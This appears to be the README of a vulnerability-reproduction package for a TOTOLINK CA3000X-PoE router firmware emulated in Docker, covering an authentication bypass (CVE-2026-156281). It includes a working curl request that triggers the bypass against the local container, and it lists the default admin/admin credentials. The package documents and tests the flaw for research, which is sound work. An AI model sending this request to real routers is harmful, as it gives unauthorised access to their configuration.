# TOTOLINK CA3000X-PoE V9.4.0cu.905 —— 完整固件镜像 + CVE-2026-156281 复现交付

本目录是交付根目录。包含一个原厂 rootfs 的固件拟真镜像（`role=firmware`，rootfs-userspace / qemu-user）
和 CVE-2026-156281（shttpd 请求分发器 `t=app` 分支认证绕过）的复现三件套（PoC / PCAP / 报告）。

- 交付契约：`MANIFEST.json`（镜像 digest、固件溯源、checks/verification、tar_sha256/tar_bytes、CVE 条目）
- 固件镜像说明：`FIRMWARE.md`（来源、rootfs 改动集、仿真方式、已知偏差、凭据、验证方式）
- 漏洞报告：`REPORT-CVE-2026-156281.md`
- PoC：`poc/cve-2026-156281.py`
- 证据：`evidence/CVE-2026-156281.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/`

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156281 | PASS | 72 | evidence/CVE-2026-156281.pcap | poc/cve-2026-156281.py | REPORT-CVE-2026-156281.md | unauthenticated POST /cgi-bin/cstecgi.cgi?t=app (no cookie/token) returns vendor handler data (getSysStatusCfg -> model CA3000X-PoE / fmVersion V9.4.0cu.905, getLanCfg -> lanIp 192.168.1.1, getWizardCfg -> russiaSupport/iptvCfg object); same body without query, with ?t=app&p=x and with a wrong token all return {'errcode':-1,'errmsg':'token invalid'} |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['images'][0];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'ca3000x_full:9.4.0cu.905' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 digest
```

## 启动与访问

```bash
docker run -dP --name ca3000x-cve "$IMG"
docker port ca3000x-cve 80/tcp        # -P 每次重新分配宿主端口，务必现查
PORT=$(docker port ca3000x-cve 80/tcp | head -1 | sed 's/.*://')
```

启动后 `docker logs ca3000x-cve` 应看到：

```
==== CA3000X-PoE boot ... ====
session store before shttpd start:
-rw-r--r-- 1 root root 0 ... temp_status
starting: /usr/sbin/shttpd -root /web -ports 80
shttpd 1.42 started on port(s) 80, serving /web
```

一键验证（应看到首页跳转 302、`index.html` 200、未认证的 `getSysStatusCfg` 对照被拒）：

```bash
curl --noproxy '*' -sS -o /dev/null -w 'GET /           -> %{http_code}\n' "http://127.0.0.1:$PORT/"
curl --noproxy '*' -sS -o /dev/null -w 'GET /index.html -> %{http_code}\n' "http://127.0.0.1:$PORT/index.html"
# 对照（正常路径，应返回 token invalid）
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi" \
     -H 'Content-Type: application/json' --data '{"topicurl":"getWizardCfg"}'; echo
# 触发（漏洞，应返回设备信息）
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi?t=app" \
     -H 'Content-Type: application/json' --data '{"topicurl":"getSysStatusCfg"}'; echo
```

完整复现与取证步骤见 `REPORT-CVE-2026-156281.md` §4。

## 默认凭据

- Web 后台：`admin` / `admin`（固件 `etc/config/system` 的出厂默认值）。
- **已知现象（非直觉的坑）**：本镜像里 `loginAuth` 登录流程未跑通——按页面 JS 的提交方式
  （`username`/`password` 各取 md5）会被拒（`pass_error_flag` 递增），多次失败后返回
  `Login restricted`。这不是镜像坏了，而是本镜像只做 qemu-user 用户态启动、没有跑完整
  OpenWrt 启动链；CVE 复现不使用登录。需要用登录态做别的事时，请按 `FIRMWARE.md` 的
  「已知偏差」自行评估。
- 无环境变量覆盖、无持久化卷：`docker restart`/`docker rm` 后状态回到出厂态（`/tmp` 被重建）。

## 已知现象

- 这是 **qemu-user 用户态仿真**（`fidelity=rootfs-userspace`，`emulation.mode=qemu-user`，arch aarch64），
  **不是整机/内核级仿真**：无 guest 内核、无设备树、无内核模块（MT7981 平台/switch/无线/PoE 驱动）、
  无 MTD/闪存/factory 分区、无无线射频与 PoE 硬件。逐条清单见 `FIRMWARE.md` 与 `MANIFEST.json`
  的 `emulation.limitations`。
- 只启动了厂商 Web 服务 `/usr/sbin/shttpd`（`-root /web -ports 80`），没有跑 OpenWrt procd/rcS、
  `/usr/bin/cs_init` 以及 dropbear/dnsmasq/easymesh/wifi 等其它守护进程。
- 因此依赖接口、射频、流量统计、云端回调的页面/handler 可能报错或只返回出厂默认值；
  读 `/proc/mtd` 的厂商工具（`cs mac` 等）不可用；`getSysStatusCfg` 的 `sn` 为空。
- 容器内 `/dev`、`/proc`、`/sys`、`/etc/{hosts,hostname,resolv.conf}` 由 Docker 挂载并覆盖
  rootfs 同名路径；`/dev/urandom` 存在（shttpd 启动时据此生成 `session_id`）。
- 服务为 SHTTPD 1.42，默认 `HTTP/1.0` + `Connection: close`；不要用 HTTP keep-alive 客户端假设。
- 固件镜像未做任何瘦身/裁剪；厂商原始文件全部保留。

## 安全声明

- 默认口令弱（`admin`/`admin`），且本镜像带有可被未认证利用的已知漏洞 **CVE-2026-156281**
  （`POST /cgi-bin/cstecgi.cgi?t=app` 无需凭据即可调用受保护 handler 读取配置）。
- `docker run -P` 会把端口发布到宿主**所有接口**；**严禁**把该容器暴露到公网或不可信网络，
  仅在受控/隔离的实验环境（例如只绑定回环）中使用。
- 镜像内运行的是厂商固件二进制（不可信代码），但没有挂载宿主目录/凭据，也没有 docker.sock，
  不需要 `--privileged` / `--cap-add` / `--device` / `--network host`。

## 这个环境不展示什么（边界）

- 不展示整机行为：内核、驱动、无线/射频、MTD/factory 数据、PoE/交换、按键/LED、看门狗。
- 不展示写类 handler 的动态效果（`UploadFirmwareFile` / `FirmwareUpgrade` / `RebootSystem` /
  `LoadDefSettings` 等未在本次复现中执行）；报告里的“可写/可重启/可升级”影响面是引用公告，
  不是本环境实测。
- 不展示正常登录后的会话行为（`loginAuth` 在本镜像未跑通，见上）。
- 未在真实设备上测试。
- 漏洞复现只证明「查询串带 `t=app` 且不带 `p` 时绕过 flag/token 检查调用 `topicurl` handler」，
  证据见 `REPORT-CVE-2026-156281.md` 与 `evidence/CVE-2026-156281.pcap`（72 帧，含本次 nonce）。
